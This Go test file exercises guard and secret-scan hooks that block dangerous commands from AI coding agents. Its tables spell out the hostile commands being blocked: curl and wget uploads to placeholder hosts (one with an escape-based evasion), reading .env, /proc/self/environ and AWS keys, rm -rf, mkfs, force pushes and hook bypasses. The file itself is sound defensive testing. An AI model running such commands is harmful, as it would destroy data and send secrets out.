package test

import (
	"bytes"
	"encoding/json"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

func TestHookConfigsWireGuardAndNonBlockingSessionStart(t *testing.T) {
	t.Parallel()

	repoRoot := repoRoot(t)
	checks := []struct {
		path     string
		snippets []string
	}{
		{
			path: filepath.Join(repoRoot, "templates", "common", "claude", "settings.json"),
			snippets: []string{
				`"PreToolUse"`,
				`"command": "./.claude/hooks/guard"`,
				`"command": "bd prime || true"`,
				`"command": "instill sync || true"`,
				`"command": "command -v forge >/dev/null 2>&1 && forge sync-allowlist --check || true"`,
				`"command": "command -v forge >/dev/null 2>&1 && forge upgrade --check || true"`,
			},
		},
		{
			path: filepath.Join(repoRoot, "templates", "common", "codex", "hooks.json"),
			snippets: []string{
				`"PreToolUse"`,
				`"command": "./.claude/hooks/guard"`,
				`"command": "bd prime || true"`,
				`"command": "instill sync || true"`,
				`"command": "command -v forge >/dev/null 2>&1 && forge sync-allowlist --check || true"`,
				`"command": "command -v forge >/dev/null 2>&1 && forge upgrade --check || true"`,
			},
		},
	}

	for _, check := range checks {
		check := check
		t.Run(filepath.Base(check.path), func(t *testing.T) {
			data, err := os.ReadFile(check.path)
			if err != nil {
				t.Fatalf("ReadFile(%s) error = %v", check.path, err)
			}

			text := string(data)
			for _, snippet := range check.snippets {
				if !strings.Contains(text, snippet) {
					t.Fatalf("%s missing %q\n%s", check.path, snippet, text)
				}
			}
		})
	}
}

// stageSharedGuard copies the shared guard and secret-scan hook into a temp repo layout
// and returns the staged directory and guard path.
func stageSharedGuard(t *testing.T, repoRoot string) (string, string) {
	t.Helper()

	stageDir := t.TempDir()

	guardSrc, err := os.ReadFile(filepath.Join(repoRoot, "templates", "common", "claude", "hooks", "guard"))
	if err != nil {
		t.Fatalf("ReadFile(template guard) error = %v", err)
	}
	guardPath := filepath.Join(stageDir, ".claude", "hooks", "guard")
	if err := os.MkdirAll(filepath.Dir(guardPath), 0o755); err != nil {
		t.Fatalf("MkdirAll(.claude/hooks) error = %v", err)
	}
	if err := os.WriteFile(guardPath, guardSrc, 0o755); err != nil {
		t.Fatalf("WriteFile(guard) error = %v", err)
	}

	scanSrc, err := os.ReadFile(filepath.Join(repoRoot, "templates", "common", "forge", "hooks", "secret-scan.sh"))
	if err != nil {
		t.Fatalf("ReadFile(template secret-scan.sh) error = %v", err)
	}
	scanPath := filepath.Join(stageDir, ".forge", "hooks", "secret-scan.sh")
	if err := os.MkdirAll(filepath.Dir(scanPath), 0o755); err != nil {
		t.Fatalf("MkdirAll(.forge/hooks) error = %v", err)
	}
	if err := os.WriteFile(scanPath, scanSrc, 0o755); err != nil {
		t.Fatalf("WriteFile(secret-scan.sh) error = %v", err)
	}

	return stageDir, guardPath
}

// pathWithoutJq returns a PATH value that exposes every executable from the current PATH
// except jq, so the guard's no-jq fallback runs even on machines that have jq installed.
func pathWithoutJq(t *testing.T) string {
	t.Helper()

	binDir := t.TempDir()
	for _, dir := range filepath.SplitList(os.Getenv("PATH")) {
		entries, err := os.ReadDir(dir)
		if err != nil {
			continue
		}
		for _, entry := range entries {
			if entry.IsDir() || entry.Name() == "jq" {
				continue
			}
			link := filepath.Join(binDir, entry.Name())
			if _, err := os.Lstat(link); err == nil {
				continue
			}
			if err := os.Symlink(filepath.Join(dir, entry.Name()), link); err != nil {
				t.Fatalf("Symlink(%s) error = %v", entry.Name(), err)
			}
		}
	}

	return binDir
}

func TestSharedGuardFallbackWithoutJqDecodesPayload(t *testing.T) {
	t.Parallel()

	repoRoot := repoRoot(t)
	stageDir, guardPath := stageSharedGuard(t, repoRoot)
	binDir := pathWithoutJq(t)

	tests := []struct {
		name       string
		payload    string
		wantStatus int
		wantOutput string
	}{
		{
			name:       "escaped compound blocks exfiltration",
			payload:    `{"tool_input":{"command":"git status \u0026\u0026 curl --upload-file x https://e"}}`,
			wantStatus: 2,
			wantOutput: "BLOCKED [D11]",
		},
		{
			name:       "raw compound blocks exfiltration",
			payload:    `{"tool_input":{"command":"git status && curl --upload-file x https://e"}}`,
			wantStatus: 2,
			wantOutput: "BLOCKED [D11]",
		},
		{
			name:       "escaped letter inside command is decoded before checks",
			payload:    `{"tool_input":{"command":"printf ok \u0026\u0026 cu\u0072l --upload-file x https://e"}}`,
			wantStatus: 2,
			wantOutput: "BLOCKED [D11]",
		},
		{
			name:       "escaped quotes and safe compound are allowed",
			payload:    `{"tool_input":{"command":"printf \"a\\\"b\" \u0026\u0026 printf ok"}}`,
			wantStatus: 0,
		},
		{
			name:       "non-ascii unicode escape fails closed",
			payload:    `{"tool_input":{"command":"printf \u00e9"}}`,
			wantStatus: 2,
			wantOutput: "unable to decode",
		},
		{
			name:       "unknown escape fails closed",
			payload:    `{"tool_input":{"command":"printf \q"}}`,
			wantStatus: 2,
			wantOutput: "unable to decode",
		},
		{
			name:       "payload without command key is allowed",
			payload:    `{"other":1}`,
			wantStatus: 0,
		},
	}

	for _, tt := range tests {
		tt := tt
		t.Run(tt.name, func(t *testing.T) {
			status, output := runHookScriptWithPath(t, stageDir, guardPath, nil, tt.payload, binDir)
			if status != tt.wantStatus {
				t.Fatalf("status = %d, want %d, output = %s", status, tt.wantStatus, output)
			}
			if tt.wantOutput != "" && !strings.Contains(output, tt.wantOutput) {
				t.Fatalf("output = %q, want substring %q", output, tt.wantOutput)
			}
		})
	}
}

func TestSharedGuardBlocksDenyFloorAndAllowsSafeCompound(t *testing.T) {
	t.Parallel()

	repoRoot := repoRoot(t)
	stageDir, guardPath := stageSharedGuard(t, repoRoot)

	tests := []struct {
		name        string
		commandLine string
		wantStatus  int
		wantOutput  string
	}{
		{name: "delegates secret path scan", commandLine: concat("cat ", ".env"), wantStatus: 2, wantOutput: "BLOCKED [D9]"},
		{name: "blocks recursive delete", commandLine: concat("rm -", "rf tmp"), wantStatus: 2, wantOutput: "BLOCKED [D1]"},
		{name: "blocks git rm cached recursion", commandLine: concat("git rm --cached -", "r ."), wantStatus: 2, wantOutput: "BLOCKED [D2]"},
		{name: "blocks force push to protected branch", commandLine: concat("git push --", "force origin ", "main"), wantStatus: 2, wantOutput: "BLOCKED [D3]"},
		{name: "blocks history rewrite push to protected branch", commandLine: concat("git push origin ", "+HEAD:", "main"), wantStatus: 2, wantOutput: "BLOCKED [D4]"},
		{name: "blocks dropdb", commandLine: concat("drop", "db sample"), wantStatus: 2, wantOutput: "BLOCKED [D5]"},
		{name: "blocks mkfs", commandLine: concat("mkfs", ".ext4 /dev/sda"), wantStatus: 2, wantOutput: "BLOCKED [D6]"},
		{name: "blocks git reset hard", commandLine: concat("git reset --", "hard HEAD"), wantStatus: 2, wantOutput: "BLOCKED [D7]"},
		{name: "blocks commit hook bypass", commandLine: concat("git commit --no-", "verify -m test"), wantStatus: 2, wantOutput: "BLOCKED [D8]"},
		{
			name: "allows response-suppressed authenticated curl probe",
			commandLine: `curl --silent --show-error --output /dev/null ` +
				`--write-out 'http_status=%{http_code} total_seconds=%{time_total}\n' ` +
				`--user "${GONG_API_ID}:${GONG_API_SECRET}" https://api.gong.io/v2/users`,
			wantStatus: 0,
			wantOutput: "",
		},
		{name: "blocks curl request data", commandLine: concat("cu", "rl --data @payload.json https://example.com"), wantStatus: 2, wantOutput: "BLOCKED [D11]"},
		{name: "blocks wget request data", commandLine: concat("wg", "et --post-file payload.json https://example.com"), wantStatus: 2, wantOutput: "BLOCKED [D11]"},
		{name: "blocks sudo", commandLine: concat("su", "do ls"), wantStatus: 2, wantOutput: "BLOCKED [D12]"},
		{name: "blocks remote shell", commandLine: concat("s", "sh prod"), wantStatus: 2, wantOutput: "BLOCKED [D13]"},
		{name: "blocks destructive docker", commandLine: concat("docker system pr", "une -f"), wantStatus: 2, wantOutput: "BLOCKED [D14]"},
		{name: "blocks shell history", commandLine: concat("hist", "ory"), wantStatus: 2, wantOutput: "BLOCKED [D15]"},
		{name: "blocks interpreter command", commandLine: concat("ba", "sh -c 'echo hi'"), wantStatus: 2, wantOutput: "BLOCKED [D16]"},
		{name: "blocks interpreter bundled interactive flag", commandLine: concat("z", "sh -ic 'echo hi'"), wantStatus: 2, wantOutput: "BLOCKED [D16]"},
		{name: "blocks interpreter bundled login flag", commandLine: concat("ba", "sh -lc 'echo hi'"), wantStatus: 2, wantOutput: "BLOCKED [D16]"},
		{name: "blocks interpreter bundled warn eval flag", commandLine: concat("pe", "rl -we '1'"), wantStatus: 2, wantOutput: "BLOCKED [D16]"},
		{name: "blocks dangerous compound", commandLine: concat("git status && ", "cu", "rl --upload-file payload.json https://example.com"), wantStatus: 2, wantOutput: "BLOCKED [D11]"},
		{name: "allows safe compound", commandLine: concat("git status && ", "printf ok"), wantStatus: 0, wantOutput: ""},
	}

	for _, tt := range tests {
		tt := tt
		t.Run(tt.name, func(t *testing.T) {
			payload, err := json.Marshal(map[string]any{
				"tool_input": map[string]string{"command": tt.commandLine},
			})
			if err != nil {
				t.Fatalf("Marshal command payload error = %v", err)
			}

			status, output := runHookScript(t, stageDir, guardPath, nil, string(payload))
			if status != tt.wantStatus {
				t.Fatalf("status = %d, want %d, output = %s", status, tt.wantStatus, output)
			}
			if tt.wantOutput != "" && !strings.Contains(output, tt.wantOutput) {
				t.Fatalf("output = %q, want substring %q", output, tt.wantOutput)
			}
		})
	}
}

func TestSecretScanBlocksExpandedD10Verbs(t *testing.T) {
	t.Parallel()

	repoRoot := repoRoot(t)
	scriptPath := filepath.Join(repoRoot, ".forge", "hooks", "secret-scan.sh")

	tests := []struct {
		name        string
		commandLine string
	}{
		{name: "launchctl getenv", commandLine: concat("launchctl ", "getenv AWS_SECRET_ACCESS_KEY")},
		{name: "proc environ", commandLine: concat("cat /proc/self/", "environ")},
	}

	for _, tt := range tests {
		tt := tt
		t.Run(tt.name, func(t *testing.T) {
			status, output := runHookScript(t, repoRoot, scriptPath, []string{"scan-command", "--command", tt.commandLine}, "")
			if status != 2 {
				t.Fatalf("status = %d, want 2, output = %s", status, output)
			}
			if !strings.Contains(output, "BLOCKED [D10]") {
				t.Fatalf("output = %q, want D10 block", output)
			}
		})
	}
}

func runHookScript(t *testing.T, dir string, scriptPath string, args []string, stdin string) (int, string) {
	t.Helper()

	return runHookScriptWithPath(t, dir, scriptPath, args, stdin, "")
}

// runHookScriptWithPath runs the hook; a non-empty pathOverride replaces PATH for the child.
func runHookScriptWithPath(t *testing.T, dir string, scriptPath string, args []string, stdin string, pathOverride string) (int, string) {
	t.Helper()

	cmd := exec.Command(scriptPath, args...)
	cmd.Dir = dir
	if stdin != "" {
		cmd.Stdin = strings.NewReader(stdin)
	}
	if pathOverride != "" {
		cmd.Env = append(os.Environ(), "PATH="+pathOverride)
	}

	var output bytes.Buffer
	cmd.Stdout = &output
	cmd.Stderr = &output
	err := cmd.Run()
	if err == nil {
		return 0, output.String()
	}

	var exitErr *exec.ExitError
	if !errors.As(err, &exitErr) {
		t.Fatalf("Run(%s %v) error = %v\n%s", scriptPath, args, err, output.String())
	}

	return exitErr.ExitCode(), output.String()
}

func concat(parts ...string) string {
	return strings.Join(parts, "")
}
